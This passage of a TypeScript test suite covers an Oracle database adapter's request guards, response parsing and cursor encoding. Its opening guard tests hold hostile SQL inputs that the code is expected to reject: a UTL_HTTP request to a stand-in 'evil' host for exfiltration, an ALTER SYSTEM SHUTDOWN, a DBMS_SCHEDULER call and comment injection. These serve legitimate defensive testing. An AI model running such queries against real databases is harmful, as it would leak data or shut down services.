        serviceSchemaSnapshot: SNAPSHOT_QUERY,
        resolvedOutbound: { query: 'SELECT DBMS_SCHEDULER.STIME() FROM DUAL' },
      })),
    ).toThrow(/DBMS_SCHEDULER/);
  });

  it('runs guard — rejects UTL_HTTP exfiltration', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        serviceSchemaSnapshot: SNAPSHOT_QUERY,
        resolvedOutbound: { query: "SELECT UTL_HTTP.REQUEST('http://evil/x') FROM DUAL" },
      })),
    ).toThrow(/UTL_HTTP/);
  });

  it('runs guard — rejects ALTER SYSTEM', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        serviceSchemaSnapshot: SNAPSHOT_QUERY,
        resolvedOutbound: { query: 'ALTER SYSTEM SHUTDOWN' },
      })),
    ).toThrow(/ALTER SYSTEM/);
  });

  it('runs guard — rejects line comment --', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        serviceSchemaSnapshot: SNAPSHOT_QUERY,
        resolvedOutbound: { query: 'SELECT 1 FROM DUAL -- evil' },
      })),
    ).toThrow(/comment markers/);
  });

  it('runs guard — rejects block comment', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        serviceSchemaSnapshot: SNAPSHOT_QUERY,
        resolvedOutbound: { query: 'SELECT /* evil */ 1 FROM DUAL' },
      })),
    ).toThrow(/comment markers/);
  });

  it('throws when query missing', () => {
    expect(() =>
      oracleHandshakeAdapter.assembleRequest(buildInput({
        profile,
        serviceSchemaSnapshot: SNAPSHOT_QUERY,
        resolvedOutbound: {},
      })),
    ).toThrow(/'query' system field is required/);
  });

  it('does NOT auto-inject limit/offset (raw query owners pagination)', () => {
    const out = oracleHandshakeAdapter.assembleRequest(buildInput({
      profile,
      serviceSchemaSnapshot: SNAPSHOT_QUERY,
      resolvedOutbound: { query: 'SELECT 1 FROM DUAL' },
    }));
    expect(out.parameters).toEqual({});  // no auto __off/__lim
    expect((out as any).limit).toBeUndefined();
    expect((out as any).offset).toBeUndefined();
  });
});

// ════════════════════════════════════════════════════════════════════
// parseResponse — table:insert (Path A via outBinds.__externalId__)
// ════════════════════════════════════════════════════════════════════

describe('parseResponse — table:insert', () => {
  const profile = oracleHandshakeAdapter.actionProfile('table', 'insert');

  it('captures externalId from outBinds.__externalId__[0] (Oracle wraps RETURNING in array)', () => {
    const raw = { rowsAffected: 1, outBinds: { __externalId__: [42] } };
    const items = oracleHandshakeAdapter.parseResponse(raw, profile);

    expect(items).toHaveLength(1);
    expect(items[0]!.identity).toEqual({ externalId: '42' });
    expect(items[0]!.fields._externalId).toBe('42');
    expect(items[0]!.fields._rowsAffected).toBe(1);
  });

  it('handles unwrapped outBinds value (driver variant)', () => {
    const raw = { rowsAffected: 1, outBinds: { __externalId__: 99 } };
    const items = oracleHandshakeAdapter.parseResponse(raw, profile);
    expect(items[0]!.identity).toEqual({ externalId: '99' });
  });

  it('handles envelope shape {success, data}', () => {
    const raw = { success: true, data: { rowsAffected: 1, outBinds: { __externalId__: [5] } } };
    const items = oracleHandshakeAdapter.parseResponse(raw, profile);
    expect(items[0]!.identity).toEqual({ externalId: '5' });
  });

  it('handles BigInt-like string externalId (large NUMBER beyond MAX_SAFE_INTEGER)', () => {
    const raw = { rowsAffected: 1, outBinds: { __externalId__: ['9007199254740993'] } };
    const items = oracleHandshakeAdapter.parseResponse(raw, profile);
    expect(items[0]!.identity).toEqual({ externalId: '9007199254740993' });
    expect(items[0]!.fields._externalId).toBe('9007199254740993');
  });

  it('preserves "0" as legitimate identity (legacy tables starting at 0)', () => {
    const raw = { rowsAffected: 1, outBinds: { __externalId__: [0] } };
    const items = oracleHandshakeAdapter.parseResponse(raw, profile);
    expect(items[0]!.identity).toEqual({ externalId: '0' });
  });

  it('returns null identity when no outBinds (no IDENTITY/PK table)', () => {
    const raw = { rowsAffected: 1 };
    const items = oracleHandshakeAdapter.parseResponse(raw, profile);
    expect(items[0]!.identity).toBeNull();
    expect(items[0]!.fields._rowsAffected).toBe(1);
  });

  it('returns null identity when outBinds.__externalId__ empty array', () => {
    const raw = { rowsAffected: 1, outBinds: { __externalId__: [] } };
    const items = oracleHandshakeAdapter.parseResponse(raw, profile);
    expect(items[0]!.identity).toBeNull();
  });

  it('returns null identity when outBinds.__externalId__ is null', () => {
    const raw = { rowsAffected: 1, outBinds: { __externalId__: null } };
    const items = oracleHandshakeAdapter.parseResponse(raw, profile);
    expect(items[0]!.identity).toBeNull();
  });

  it('returns empty when rawResponse null', () => {
    expect(oracleHandshakeAdapter.parseResponse(null, profile)).toEqual([]);
  });
});

describe('parseResponse — table:update', () => {
  const profile = oracleHandshakeAdapter.actionProfile('table', 'update');

  it('surfaces rowsAffected', () => {
    const raw = { rowsAffected: 3 };
    const items = oracleHandshakeAdapter.parseResponse(raw, profile);
    expect(items).toHaveLength(1);
    expect(items[0]!.fields._rowsAffected).toBe(3);
    expect(items[0]!.identity).toBeNull();
  });

  it('handles missing rowsAffected (defensive)', () => {
    const raw = {};
    const items = oracleHandshakeAdapter.parseResponse(raw, profile);
    expect(items[0]!.fields._rowsAffected).toBeUndefined();
  });
});

describe('parseResponse — table:select / query:execute', () => {
  const selectProfile = oracleHandshakeAdapter.actionProfile('table', 'select');
  const execProfile   = oracleHandshakeAdapter.actionProfile('query', 'execute');

  it('flattens rows from inner.rows (oracledb shape)', () => {
    const raw = {
      rows: [
        { ID: 1, EMAIL: 'a@x.com' },
        { ID: 2, EMAIL: 'b@x.com' },
      ],
    };
    const items = oracleHandshakeAdapter.parseResponse(raw, selectProfile);

    expect(items).toHaveLength(2);
    expect(items[0]!.fields).toEqual({ ID: 1, EMAIL: 'a@x.com' });
    expect(items[0]!.identity).toBeNull();
  });

  it('handles direct array (no envelope rows)', () => {
    const raw = [{ ID: 1, EMAIL: 'a@x.com' }];
    const items = oracleHandshakeAdapter.parseResponse(raw, execProfile);
    expect(items).toHaveLength(1);
  });

  it('handles {success, data: {rows}} envelope', () => {
    const raw = { success: true, data: { rows: [{ ID: 1 }] } };
    const items = oracleHandshakeAdapter.parseResponse(raw, selectProfile);
    expect(items).toHaveLength(1);
    expect(items[0]!.fields.ID).toBe(1);
  });

  it('falls back to recordset key (legacy executor shape compat)', () => {
    const raw = { recordset: [{ ID: 1 }] };
    const items = oracleHandshakeAdapter.parseResponse(raw, execProfile);
    expect(items).toHaveLength(1);
  });

  it('returns empty when rows missing', () => {
    expect(oracleHandshakeAdapter.parseResponse({ rows: undefined }, execProfile)).toEqual([]);
  });
});

// ════════════════════════════════════════════════════════════════════
// extractContinuationToken
// ════════════════════════════════════════════════════════════════════

describe('extractContinuationToken', () => {
  const batchProfile  = oracleHandshakeAdapter.actionProfile('table', 'select');
  const singleProfile = oracleHandshakeAdapter.actionProfile('table', 'insert');

  it('encodes meta.nextOffset as cursor (s: oracle)', () => {
    const raw = {
      data: { rows: [], rowsAffected: 100 },
      meta: { nextOffset: 100 },
    };
    const token = oracleHandshakeAdapter.extractContinuationToken!(raw, batchProfile);
    expect(token).not.toBeNull();
    const decoded = decodeCursor(token!);
    expect(decoded?.k).toBe('offset');
    expect(decoded?.v).toBe(100);
    expect(decoded?.s).toBe('oracle');
  });

  it('falls back to inner.nextOffset when meta absent', () => {
    const raw = { rows: [], nextOffset: 50 };
    const token = oracleHandshakeAdapter.extractContinuationToken!(raw, batchProfile);
    expect(decodeCursor(token!)?.v).toBe(50);
  });

  it('returns null when no nextOffset', () => {
    expect(oracleHandshakeAdapter.extractContinuationToken!({ rows: [] }, batchProfile)).toBeNull();
  });

  it('returns null for non-batch profile (insert)', () => {
    const raw = { meta: { nextOffset: 100 } };
    expect(oracleHandshakeAdapter.extractContinuationToken!(raw, singleProfile)).toBeNull();
  });

  it('rejects negative nextOffset', () => {
    const raw = { meta: { nextOffset: -1 } };
    expect(oracleHandshakeAdapter.extractContinuationToken!(raw, batchProfile)).toBeNull();
  });
});

// ════════════════════════════════════════════════════════════════════
// cursor encoding (service discriminator)
// ════════════════════════════════════════════════════════════════════

describe('encodeCursor / decodeCursor', () => {
  it('round-trips offset', () => {
    const enc = encodeCursor({ k: 'offset', v: 500 });
    const dec = decodeCursor(enc);
    expect(dec?.k).toBe('offset');
    expect(dec?.v).toBe(500);
    expect(dec?.s).toBe('oracle');
  });

  it('hardcodes s="oracle" inside encode', () => {
    const enc = encodeCursor({ k: 'offset', v: 0 });
    const obj = JSON.parse(enc);
    expect(obj.s).toBe('oracle');
  });

  it('rejects non-oracle cursors (cross-service replay defense)', () => {
    const mssqlCursor = JSON.stringify({ k: 'offset', v: 100, s: 'mssql' });
    expect(decodeCursor(mssqlCursor)).toBeNull();

    const mysqlCursor = JSON.stringify({ k: 'offset', v: 100, s: 'mysql' });
    expect(decodeCursor(mysqlCursor)).toBeNull();

    const graphCursor = JSON.stringify({ n: 'X', v: 'graph' });
    expect(decodeCursor(graphCursor)).toBeNull();
  });

  it('rejects unknown kind', () => {
    const wrong = JSON.stringify({ k: 'keyset', v: 100, s: 'oracle' });
    expect(decodeCursor(wrong)).toBeNull();
  });

  it('rejects negative offset', () => {
    const wrong = JSON.stringify({ k: 'offset', v: -1, s: 'oracle' });
    expect(decodeCursor(wrong)).toBeNull();
  });

  it('rejects malformed JSON', () => {
    expect(decodeCursor('not-json')).toBeNull();
  });

  it('rejects empty/non-string tokens', () => {
    expect(decodeCursor('')).toBeNull();
    expect(decodeCursor(undefined)).toBeNull();
    expect(decodeCursor(null)).toBeNull();
    expect(decodeCursor(42)).toBeNull();
  });
});

// ════════════════════════════════════════════════════════════════════
// auto-registration (side-effect)
// ════════════════════════════════════════════════════════════════════

describe('auto-registration', () => {
  it('adapter is registered in the registry on import', async () => {
    const { getAdapter } = await import('./registry');
    const found = getAdapter('oracle');
    expect(found).toBe(oracleHandshakeAdapter);
  });
});
